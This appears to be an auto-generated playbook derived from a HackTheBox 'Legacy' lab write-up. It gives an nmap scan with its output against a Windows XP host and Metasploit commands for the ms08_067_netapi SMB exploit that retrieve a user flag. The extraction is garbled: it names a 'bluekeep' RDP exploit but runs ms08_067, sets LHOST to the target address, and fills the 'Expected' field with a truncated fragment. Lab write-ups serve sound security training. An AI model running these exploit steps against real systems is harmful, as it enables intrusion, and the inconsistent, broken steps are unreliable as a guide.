# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-922F031577EEA4F2`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Legacy/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Legacy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -o Legacy.nmap also looks like rdp on port 3389

## Concept

nmap -sC -sV {target_ip} -o Legacy.nmap also looks like rdp on port 3389

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- smb

## Tools

nmap, file, john

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Legacy.nmap also looks like rdp on port 3389

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-18 21:29 EST
Nmap scan report for {target_ip}
Host is up (0.048s latency).
Not shown: 997 filtered ports
PORT     STATE  SERVICE       VERSION
139/tcp  open   netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open   microsoft-ds  Windows XP microsoft-ds
3389/tcp closed ms-wbt-server
Service Info: OSs: Windows, Windows XP; CPE: cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_xp

Host script results:
|_clock-skew: mean: -3h56m34s, deviation: 1h24m51s, median: -4h56m35s
|_nbstat: NetBIOS name: LEGACY, NetBIOS user: , NetBIOS MAC: 00:50:56:b9:77:8e (VMware)
| smb-os-discovery: 
|   OS: Windows XP (Windows 2000 LAN Manager)
|   OS CPE: cpe:/o:microsoft:windows_xp::-
|   Computer name: legacy
|   NetBIOS computer name: LEGACY\x00
|   Workgroup: HTB\x00
|_  System time: 2020-11-19T01:33:18+02:00
| smb-security-mode: 
|   account_used: 
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: d

### analysis: smb

We can look for exploits in metasploit. search rdp shows us an interesting exploit called "bluekeep" Let's set up the exploit: Note: {target_ip} should be replaced with your own ip Looking around the directories a bit, I see C:\Documents and Settings\john\Desktop, which has a user.txt file in it I must have spent like 10 minutes trying the type and more and other commands to cat out the file. After writing help, it turns out cat is an available command. cat user.txt give us the user flag: e69af0

Documented artifact:
use exploit/windows/smb/ms08_067_netapi
set RHOST {target_ip}
set LHOST {target_ip}
run

**Expected:** shows us an interesting exploit called "bluekeep" Let's set up the exploit: Note: 10.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Legacy/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Legacy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
